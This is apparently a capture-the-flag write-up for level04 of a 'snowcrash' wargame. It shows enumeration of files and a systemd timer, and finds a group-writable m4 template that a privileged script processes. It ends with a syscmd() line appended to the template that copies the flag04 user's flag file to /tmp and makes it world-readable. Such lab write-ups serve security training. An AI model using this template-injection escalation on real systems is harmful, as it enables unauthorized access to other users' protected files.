# LEVEL04

## 1. Investigation of the user 'level04' and find all the files owend by the user 'flag04' and the group 'babel'.

```bash
level04@snowcrash:~$ id
uid=1005(level04) gid=1007(level04) groups=1007(level04),987(babel),1001(levelgroup)
level04@snowcrash:~$ find / -user flag04 2>/dev/null
/var/log/babel
/var/log/babel/babel.log
/var/lib/babel
/var/lib/babel/output.conf
/var/lib/babel/output.conf.bak
/var/lib/babel/output.conf.sha256
/home/flag04
level04@snowcrash:~$ find / -group babel 2>/dev/null
/var/lib/babel/templates
/var/lib/babel/templates/template.m4
```

## 2. Check processes

```bash
level04@snowcrash:~$ ps -f -u flag04
UID          PID    PPID  C STIME TTY          TIME CMD
level04@snowcrash:~$ ps -f -g babel
UID          PID    PPID  C STIME TTY          TIME CMD
level04@snowcrash:~$ systemctl list-timers --all --no-pager
NEXT                            LEFT LAST                              PASSED UNIT                           ACTIVATES                       
Tue 2026-12-29 14:49:45 UTC       6s Tue 2026-12-29 14:49:14 UTC      23s ago babel.timer                    babel.service
...
level04@snowcrash:~$ systemctl status babel.service 
○ babel.service - Babel configuration generator (one-shot)
     Loaded: loaded (/etc/systemd/system/babel.service; static)
     Active: inactive (dead) since Tue 2026-12-29 15:35:33 UTC; 18s ago
TriggeredBy: ● babel.timer
    Process: 10816 ExecStart=/opt/snowcrash/level04/babel.sh (code=exited, status=0/SUCCESS)
   Main PID: 10816 (code=exited, status=0/SUCCESS)
        CPU: 16ms
```

## 3. Inspect babel.sh

```bash
level04@snowcrash:~$ l -l /opt/snowcrash/level04/
total 8
-rwxr-xr-x 1 root root 4241 Jun  9  2026 babel.sh*
level04@snowcrash:~$ cat /opt/snowcrash/level04/babel.sh 
...
# Check for supplementary include fragments
FRAGMENT_COUNT=0
for frag in "${TEMPLATE_DIR}"/*.m4.d; do
    [ -f "${frag}" ] || continue
    FRAGMENT_COUNT=$((FRAGMENT_COUNT + 1))
    log "Found fragment: $(basename "${frag}")"
done
[ "${FRAGMENT_COUNT}" -gt 0 ] && log "Loaded ${FRAGMENT_COUNT} fragments"

# Process the m4 template
if m4 "${TEMPLATE}" > "${OUTPUT_CONF}" 2>> "${LOG_FILE}"; then
    log "Template processed successfully"
else
    log "ERROR: m4 processing failed, restoring backup"
    if [ -f "${BACKUP_CONF}" ]; then
        cp "${BACKUP_CONF}" "${OUTPUT_CONF}"
    fi
    exit 1
fi
...
```

**Explanation:**
- `.m4`			: Files with the .m4 extension are processed by the m4 macro processor. It has 'syscmd()' macro which executes the specified command and embeds its standard output directly as the result of macro expansion.

## 4. Checkt the permissions for template.m4

```bash
level04@snowcrash:~$ ll /var/lib/babel/templates/
total 16
drwxrwxr-x 2 root   babel 4096 Jun  9  2026 .
drwxr-xr-x 3 flag04 root  4096 Jun  9  2026 ..
-rw-rw-r-- 1 root   babel 4763 Jun  9  2026 template.m4
```

## 5. Modify template.m4

```bash
level04@snowcrash:~$ cat >> /var/lib/babel/templates/template.m4 <<'EOF'
syscmd(`cp /home/flag04/.flag /tmp/level04_flag; chmod 644 /tmp/level04_flag')dnl
EOF
```